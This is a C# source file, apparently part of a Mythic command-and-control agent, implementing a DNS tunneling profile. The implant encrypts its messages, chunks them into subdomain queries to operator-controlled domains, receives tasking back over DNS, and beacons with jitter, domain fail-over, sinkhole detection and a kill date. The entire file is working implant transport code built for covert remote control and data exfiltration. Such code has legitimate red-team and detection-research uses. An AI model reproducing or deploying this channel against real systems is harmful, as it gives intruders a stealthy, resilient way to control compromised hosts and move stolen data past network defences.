using System.Security.Cryptography;
using System.Text.Json;
using Agent.Interfaces;
using Agent.Models;
using Agent.Utilities;

namespace Agent.Profiles
{
    public class DnsProfile : IProfile
    {
        private const int ProxyBurstPollMs = 100;
        private const int CheckinMaxAttempts = 3;
        private const int MaxChunkRetries = 5;
        private const int MaxRetransmits = 3;

        public string Name => "dns";

        private readonly IAgentConfig _agentConfig;
        private readonly ICryptoManager _crypt;
        private readonly ILogger _logger;
        private readonly IMessageManager _messageManager;
        private readonly IDnsTransport _transport;
        private readonly string[] _domains;
        private readonly DnsRecordType _recordType;
        private readonly string _rotation;
        private readonly int _failoverThreshold;
        private readonly int _maxQueryLength;
        private readonly int _maxSubdomainLength;
        private readonly int _maxAttempts;
        private readonly int _retryDelayMs;
        private readonly Func<int, int> _randomNext;
        private readonly uint _agentSessionId;
        private readonly Dictionary<string, int> _domainMaxDataBytes = new(StringComparer.OrdinalIgnoreCase);
        private readonly object _domainLock = new();

        private int _currentDomainIndex;
        private int _consecutiveFailures;
        private int _currentAttempt;
        private CancellationTokenSource _cancellationTokenSource = new();

        public bool HasBeaconFailed { get; private set; }
        public event EventHandler<TaskingReceivedArgs>? SetTaskingReceived;

        public DnsProfile(IAgentConfig config, ICryptoManager crypto, ILogger logger, IMessageManager messageManager)
            : this(config, crypto, logger, messageManager, DnsProfileConfig.Default)
        {
        }

        internal DnsProfile(
            IAgentConfig config,
            ICryptoManager crypto,
            ILogger logger,
            IMessageManager messageManager,
            DnsProfileConfig profileConfig,
            IDnsTransport? transport = null,
            int maxAttempts = 10,
            int retryDelayMs = 100,
            Func<int, int>? randomNext = null)
        {
            ArgumentNullException.ThrowIfNull(profileConfig);

            _agentConfig = config;
            _crypt = crypto;
            _logger = logger;
            _messageManager = messageManager;
            _transport = transport ?? new SocketDnsTransport(profileConfig.DnsServer);
            _domains = (profileConfig.Domains ?? [])
                .Where(d => !string.IsNullOrWhiteSpace(d))
                .Select(d => d.Trim().Trim('.'))
                .ToArray();
            _recordType = DnsWireCodec.ParseRecordType(profileConfig.RecordType);
            _rotation = string.IsNullOrWhiteSpace(profileConfig.DomainRotation)
                ? "fail-over"
                : profileConfig.DomainRotation.Trim().ToLowerInvariant();
            _failoverThreshold = Math.Max(1, profileConfig.FailoverThreshold);
            _maxQueryLength = profileConfig.MaxQueryLength >= 255 ? 254 : profileConfig.MaxQueryLength;
            _maxSubdomainLength = Math.Clamp(profileConfig.MaxSubdomainLength, 1, 63);
            _maxAttempts = maxAttempts;
            _retryDelayMs = retryDelayMs;
            _randomNext = randomNext ?? Random.Shared.Next;
            _agentSessionId = GenerateNonZeroUint32();
        }

        public async Task<CheckinResponse> Checkin(Checkin checkin)
        {
            string payload = JsonSerializer.Serialize(checkin, CheckinJsonContext.Default.Checkin);
            for (int attempt = 0; attempt < CheckinMaxAttempts; attempt++)
            {
                string response = await SendAsync(payload);
                CheckinResponse? parsed = TryParseCheckinResponse(response);
                if (parsed is not null)
                {
                    return parsed;
                }

                if (attempt + 1 < CheckinMaxAttempts && !await DelayCancelableAsync(_retryDelayMs))
                {
                    break;
                }
            }

            return new CheckinResponse { status = "failed" };
        }

        public async Task StartBeacon()
        {
            HasBeaconFailed = false;
            _currentAttempt = 0;
            _cancellationTokenSource.Dispose();
            _cancellationTokenSource = new CancellationTokenSource();

            while (!_cancellationTokenSource.Token.IsCancellationRequested)
            {
                if (_agentConfig.killDate <= DateTime.Now)
                {
                    StopBeacon();
                    break;
                }

                if (!await WaitBeforeBeaconTickAsync())
                {
                    break;
                }

                await ExecuteBeaconTickAsync();
            }
        }

        public bool StopBeacon()
        {
            _cancellationTokenSource.Cancel();
            return true;
        }

        internal async Task<string> SendAsync(string json)
        {
            if (_domains.Length == 0)
            {
                return string.Empty;
            }

            try
            {
                // MythicC2Profiles/dns expects raw (non-Base64) UUID + ciphertext bytes inside DnsPacket.Data.
                string encryptedB64 = _crypt.Encrypt(json);
                if (string.IsNullOrEmpty(encryptedB64))
                {
                    return string.Empty;
                }

                byte[] rawPayload = Convert.FromBase64String(encryptedB64);
                uint messageId = GenerateNonZeroUint32();

                if (!await SendChunksToServerAsync(messageId, rawPayload))
                {
                    return string.Empty;
                }

                byte[]? rawResponse = await ReceiveChunksFromServerAsync(messageId);
                if (rawResponse is null || rawResponse.Length == 0)
                {
                    return string.Empty;
                }

                return _crypt.Decrypt(Convert.ToBase64String(rawResponse));
            }
            catch (Exception ex)
            {
                _logger.Debug($"[dns] Send error: {ex.Message}");
                return string.Empty;
            }
        }

        private async Task<bool> SendChunksToServerAsync(uint messageId, byte[] rawPayload)
        {
            for (int retransmit = 0; retransmit <= MaxRetransmits; retransmit++)
            {
                string domain = SelectDomain();
                int chunkSize = GetMaxDataBytes(domain);
                uint totalChunks = rawPayload.Length == 0 ? 1u : (uint)(((rawPayload.Length - 1) / chunkSize) + 1);

                bool restartRequested = false;

                for (uint chunkIndex = 0; chunkIndex < totalChunks; chunkIndex++)
                {
                    DnsPacket packet = BuildUploadPacket(messageId, rawPayload, chunkSize, totalChunks, chunkIndex);
                    DnsAction? ack = await SendSingleChunkWithRetryAsync(packet, domain);
                    if (ack is null)
                    {
                        RecordDomainFailure();
                        return false;
                    }

                    if (ack == DnsAction.ReTransmit)
                    {
                        restartRequested = true;
                        break;
                    }

                    if (ack == DnsAction.ServerToAgent)
                    {
                        // The server confirmed it consumed the complete message and
                        // has a response available.
                        RecordDomainSuccess();
                        return true;
                    }

                    // AgentToServer acks an intermediate chunk; keep uploading.
                }

                if (!restartRequested)
                {
                    // The upload finished without server confirmation: a sinkhole
                    // echoes AgentToServer (0.0.0.0) for every query and MessageLost
                    // means the message is gone. Treat both as a domain failure so
                    // fail-over can trigger.
                    RecordDomainFailure();
                    return false;
                }
            }

            return false;
        }

        private async Task<DnsAction?> SendSingleChunkWithRetryAsync(DnsPacket packet, string domain)
        {
            string fqdn = DnsPacketCodec.BuildQueryFqdn(packet, domain, _maxSubdomainLength);
            for (int attempt = 0; attempt < MaxChunkRetries; attempt++)
            {
                DnsWireResponse? resp = await _transport.ExchangeAsync(fqdn, _recordType, _cancellationTokenSource.Token);
                if (resp is not null && !resp.Truncated &&
                    DnsWireCodec.TryExtractServerAck(resp, fqdn, _recordType, out DnsAction action))
                {
                    return action;
                }

                if (attempt + 1 < MaxChunkRetries && !await DelayCancelableAsync(_retryDelayMs))
                {
                    return null;
                }
            }

            return null;
        }

        private async Task<byte[]?> ReceiveChunksFromServerAsync(uint messageId)
        {
            var received = new Dictionary<uint, byte[]>();
            uint expectedTotal = 0;
            uint nextChunk = 0;
            int retransmits = 0;

            while (true)
            {
                (bool ok, DnsAction action, DnsPacket? chunk) = await RequestServerChunkAsync(messageId, nextChunk);
                if (!ok)
                {
                    // RequestServerChunkAsync already recorded the domain failures.
                    return null;
                }

                if (action == DnsAction.MessageLost)
                {
                    return null;
                }

                if (action == DnsAction.ReTransmit)
                {
                    if (++retransmits > MaxRetransmits)
                    {
                        return null;
                    }

                    received.Clear();
                    expectedTotal = 0;
                    nextChunk = 0;
                    continue;
                }

                if (chunk is null || chunk.TotalChunks == 0)
                {
                    return null;
                }

                // Reject duplicate/out-of-order/mismatched chunks so this loop cannot
                // spin forever on a server that keeps replaying stale responses.
                if (chunk.MessageId != messageId ||
                    (expectedTotal != 0 && chunk.TotalChunks != expectedTotal))
                {
                    return null;
                }

                if (chunk.CurrentChunk != nextChunk || chunk.CurrentChunk >= chunk.TotalChunks)
                {
                    return null;
                }

                expectedTotal = chunk.TotalChunks;
                received[chunk.CurrentChunk] = chunk.Data;
                if (received.Count == expectedTotal)
                {
                    RecordDomainSuccess();
                    return CombineReceivedChunks(received, expectedTotal);
                }

                nextChunk = (uint)received.Count;
            }
        }

        private async Task<(bool Ok, DnsAction Action, DnsPacket? Chunk)> RequestServerChunkAsync(uint messageId, uint chunkIndex)
        {
            var request = new DnsPacket
            {
                Action = DnsAction.ServerToAgent,
                AgentSessionId = _agentSessionId,
                MessageId = messageId,
                CurrentChunk = chunkIndex,
            };

            for (int attempt = 0; attempt < MaxChunkRetries; attempt++)
            {
                string domain = SelectDomain();
                string fqdn = DnsPacketCodec.BuildQueryFqdn(request, domain, _maxSubdomainLength);
                DnsWireResponse? resp = await _transport.ExchangeAsync(fqdn, _recordType, _cancellationTokenSource.Token);

                if (resp is not null &&
                    DnsWireCodec.TryExtractServerChunk(resp, fqdn, _recordType, out DnsAction action, out DnsPacket? packet))
                {
                    return (true, action, packet);
                }

                RecordDomainFailure();
                if (attempt + 1 < MaxChunkRetries && !await DelayCancelableAsync(_retryDelayMs))
                {
                    return (false, DnsAction.MessageLost, null);
                }
            }

            return (false, DnsAction.MessageLost, null);
        }

        private DnsPacket BuildUploadPacket(uint messageId, byte[] rawPayload, int chunkSize, uint totalChunks, uint chunkIndex)
        {
            int offset = checked((int)(chunkIndex * chunkSize));
            int len = Math.Min(chunkSize, rawPayload.Length - offset);
            byte[] slice = new byte[len];
            if (len > 0)
            {
                Buffer.BlockCopy(rawPayload, offset, slice, 0, len);
            }

            return new DnsPacket
            {
                Action = DnsAction.AgentToServer,
                AgentSessionId = _agentSessionId,
                MessageId = messageId,
                TotalChunks = totalChunks,
                CurrentChunk = chunkIndex,
                Data = slice,
            };
        }

        private static byte[]? CombineReceivedChunks(Dictionary<uint, byte[]> chunks, uint totalChunks)
        {
            int totalBytes = 0;
            for (uint i = 0; i < totalChunks; i++)
            {
                if (!chunks.TryGetValue(i, out byte[]? part))
                {
                    return null;
                }

                totalBytes += part.Length;
            }

            byte[] result = new byte[totalBytes];
            int offset = 0;
            for (uint i = 0; i < totalChunks; i++)
            {
                byte[] part = chunks[i];
                Buffer.BlockCopy(part, 0, result, offset, part.Length);
                offset += part.Length;
            }

            return result;
        }

        private int GetMaxDataBytes(string domain)
        {
            lock (_domainLock)
            {
                if (_domainMaxDataBytes.TryGetValue(domain, out int cached))
                {
                    return cached;
                }

                int computed = DnsPacketCodec.CalculateMaxDataBytes(domain, _maxQueryLength, _maxSubdomainLength);
                _domainMaxDataBytes[domain] = computed;
                return computed;
            }
        }

        private string SelectDomain()
        {
            lock (_domainLock)
            {
                if (_domains.Length == 1)
                {
                    return _domains[0];
                }

                int index = _rotation switch
                {
                    "random" => _randomNext(_domains.Length),
                    "round-robin" => AdvanceRoundRobin(),
                    _ => _currentDomainIndex,
                };

                return _domains[index];
            }
        }

        private int AdvanceRoundRobin()
        {
            int current = _currentDomainIndex;
            _currentDomainIndex = (_currentDomainIndex + 1) % _domains.Length;
            return current;
        }

        private void RecordDomainSuccess()
        {
            lock (_domainLock)
            {
                if (_rotation == "fail-over")
                {
                    _consecutiveFailures = 0;
                }
            }
        }

        private void RecordDomainFailure()
        {
            lock (_domainLock)
            {
                if (_rotation != "fail-over" || _domains.Length <= 1)
                {
                    return;
                }

                _consecutiveFailures++;
                if (_consecutiveFailures >= _failoverThreshold)
                {
                    _consecutiveFailures = 0;
                    _currentDomainIndex = (_currentDomainIndex + 1) % _domains.Length;
                }
            }
        }

        private async Task<bool> WaitBeforeBeaconTickAsync()
        {
            try
            {
                int sleepMs = Misc.GetSleep(_agentConfig.sleep, _agentConfig.jitter) * 1000;
                if (_messageManager.GetPendingOutboundPayload() is not null)
                {
                    await Task.Delay(Math.Max(ProxyBurstPollMs, sleepMs), _cancellationTokenSource.Token);
                    return true;
                }

                int waitMs = _messageManager.HasActiveProxyTraffic()
                    ? Math.Min(sleepMs, ProxyBurstPollMs)
                    : sleepMs;
                if (waitMs > 0)
                {
                    await _messageManager.WaitForProxyDataAsync(TimeSpan.FromMilliseconds(waitMs), _cancellationTokenSource.Token);
                }

                return true;
            }
            catch (OperationCanceledException)
            {
                return false;
            }
        }

        private async Task ExecuteBeaconTickAsync()
        {
            try
            {
                string payload = _messageManager.GetPendingOutboundPayload() ?? _messageManager.GetAgentResponseString();
                _messageManager.SetPendingOutboundPayload(payload);
                string responseString = await SendAsync(payload);
                if (string.IsNullOrEmpty(responseString))
                {
                    RecordBeaconFailure();
                    return;
                }

                GetTaskingResponse? gtr = JsonSerializer.Deserialize(responseString, GetTaskingResponseJsonContext.Default.GetTaskingResponse);
                if (gtr is null)
                {
                    RecordBeaconFailure();
                    return;
                }

                _messageManager.SetPendingOutboundPayload(null);
                _currentAttempt = 0;
                SetTaskingReceived?.Invoke(this, new TaskingReceivedArgs(gtr));
            }
            catch (Exception ex)
            {
                _logger.Debug($"[dns] Beacon error: {ex.Message}");
                RecordBeaconFailure();
            }
        }

        private void RecordBeaconFailure()
        {
            _currentAttempt++;
            if (_currentAttempt >= _maxAttempts)
            {
                HasBeaconFailed = true;
                _cancellationTokenSource.Cancel();
            }
        }

        private CheckinResponse? TryParseCheckinResponse(string response)
        {
            if (string.IsNullOrEmpty(response))
            {
                return null;
            }

            try
            {
                return JsonSerializer.Deserialize(response, CheckinResponseJsonContext.Default.CheckinResponse);
            }
            catch (Exception ex)
            {
                _logger.Debug($"[dns] Failed to parse checkin response: {ex.Message}");
                return null;
            }
        }

        private async Task<bool> DelayCancelableAsync(int delayMs)
        {
            try
            {
                await Task.Delay(delayMs, _cancellationTokenSource.Token);
                return true;
            }
            catch (OperationCanceledException)
            {
                return false;
            }
        }

        private static uint GenerateNonZeroUint32()
        {
            Span<byte> buf = stackalloc byte[4];
            RandomNumberGenerator.Fill(buf);
            uint val = BitConverter.ToUInt32(buf);
            return val == 0 ? 1u : val;
        }
    }
}
